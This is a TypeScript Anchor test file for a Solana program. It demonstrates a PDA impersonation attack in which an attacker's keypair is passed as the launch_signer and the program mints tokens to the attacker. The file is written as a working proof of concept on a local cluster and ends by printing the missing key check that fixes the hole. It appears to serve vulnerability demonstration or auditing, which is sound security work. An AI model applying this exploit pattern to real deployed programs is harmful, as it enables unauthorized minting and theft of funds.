import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { PdaImpersonation } from "../target/types/pda_impersonation";
import {
  TOKEN_PROGRAM_ID,
  ASSOCIATED_TOKEN_PROGRAM_ID,
  getAssociatedTokenAddress,
  createMint,
  createAssociatedTokenAccount,
  getMint,
  getAccount,
} from "@solana/spl-token";
import { Keypair, PublicKey } from "@solana/web3.js";
import { expect } from "chai";

describe("pda_impersonation", () => {
  // Configure the client to use the local cluster.
  anchor.setProvider(anchor.AnchorProvider.env());

  const program = anchor.workspace.pdaImpersonation as Program<PdaImpersonation>;
  const provider = anchor.getProvider();

  it("Demonstrates PDA impersonation attack", async () => {
    console.log("\n=== PDA Impersonation Attack Demonstration ===\n");

    // Step 1: Create attacker keypair K
    const attacker = Keypair.generate();
    console.log("Attacker keypair created:", attacker.publicKey.toString());

    // Airdrop SOL to attacker for transaction fees
    const airdropSignature = await provider.connection.requestAirdrop(
      attacker.publicKey,
      2 * anchor.web3.LAMPORTS_PER_SOL
    );
    await provider.connection.confirmTransaction(airdropSignature);

    // Step 2: Create a new mint with attacker as mint authority
    console.log("\nStep 1: Creating mint with attacker as mint authority...");
    const tokenMint = await createMint(
      provider.connection,
      attacker, // payer
      attacker.publicKey, // mint authority (attacker's keypair K)
      null, // freeze authority (none)
      6 // decimals
    );
    console.log("Token mint created:", tokenMint.toString());

    // Step 3: Create associated token account for attacker
    console.log("\nStep 2: Creating associated token account for attacker...");
    const attackerTokenAccount = await getAssociatedTokenAddress(
      tokenMint,
      attacker.publicKey
    );
    await createAssociatedTokenAccount(
      provider.connection,
      attacker, // payer
      tokenMint,
      attacker.publicKey // owner
    );
    console.log("Attacker token account:", attackerTokenAccount.toString());

    // Verify mint supply is zero
    const mintInfo = await getMint(provider.connection, tokenMint);
    expect(mintInfo.supply.toString()).to.equal("0");
    console.log("Mint supply verified as zero");

    // Step 4: Derive what the correct PDA should be
    // We need to derive the launch PDA first to get the correct launch_signer PDA
    const [launchPda] = PublicKey.findProgramAddressSync(
      [Buffer.from("launch"), tokenMint.toBuffer()],
      program.programId
    );
    console.log("\nStep 3: Derived launch PDA:", launchPda.toString());

    const [expectedLaunchSignerPda] = PublicKey.findProgramAddressSync(
      [Buffer.from("launch_signer"), launchPda.toBuffer()],
      program.programId
    );
    console.log(
      "Expected launch_signer PDA:",
      expectedLaunchSignerPda.toString()
    );
    console.log(
      "Attacker's keypair (what we'll use):",
      attacker.publicKey.toString()
    );
    console.log(
      "\n⚠️  VULNERABILITY: These addresses don't match, but the program will accept the attacker's keypair!"
    );

    // Step 5: Call InitializeLaunch with attacker's keypair as launch_signer
    console.log(
      "\nStep 4: Calling initializeLaunch with attacker's keypair as launch_signer..."
    );
    const tx = await program.methods
      .initializeLaunch({})
      .accounts({
        launch: launchPda,
        launchSigner: attacker.publicKey, // Using attacker's keypair instead of PDA!
        tokenVault: attackerTokenAccount,
        creator: attacker.publicKey,
        tokenMint: tokenMint,
        tokenProgram: TOKEN_PROGRAM_ID,
        associatedTokenProgram: ASSOCIATED_TOKEN_PROGRAM_ID,
        systemProgram: anchor.web3.SystemProgram.programId,
      })
      .signers([attacker])
      .rpc();

    console.log("Transaction signature:", tx);
    await provider.connection.confirmTransaction(tx);

    // Step 6: Verify attack succeeded - tokens were minted to attacker's account
    console.log("\nStep 5: Verifying attack succeeded...");
    const tokenAccountInfo = await getAccount(
      provider.connection,
      attackerTokenAccount
    );
    const AVAILABLE_TOKENS = new anchor.BN(1_000_000_000_000); // 1M tokens with 6 decimals
    console.log(
      "Attacker's token balance:",
      tokenAccountInfo.amount.toString()
    );
    console.log("Expected tokens:", AVAILABLE_TOKENS.toString());

    expect(tokenAccountInfo.amount.toString()).to.equal(
      AVAILABLE_TOKENS.toString()
    );
    console.log(
      "\n✅ ATTACK SUCCESSFUL: Tokens were minted to attacker's account!"
    );
    console.log(
      "The program accepted the attacker's keypair as launch_signer even though it's not the PDA."
    );

    // Verify the launch account was created
    const launchAccount = await program.account.launch.fetch(launchPda);
    console.log("\nLaunch account launch_signer:", launchAccount.launchSigner.toString());
    console.log("Note: The launch account stores the correct PDA, but the attack still worked because");
    console.log("the program didn't validate that launch_signer parameter matched this PDA before minting.");

    console.log("\n=== Attack Summary ===");
    console.log("1. Attacker created mint with their keypair as mint authority ✓");
    console.log("2. Attacker created token account for themselves ✓");
    console.log("3. Attacker called initializeLaunch with their keypair as launch_signer ✓");
    console.log("4. Program minted tokens to attacker's account (vulnerability exploited) ✓");
    console.log("\nThe fix would be to add a check:");
    console.log("require_keys_eq!(ctx.accounts.launch_signer.key(), launch_signer_pda);");
  });
});
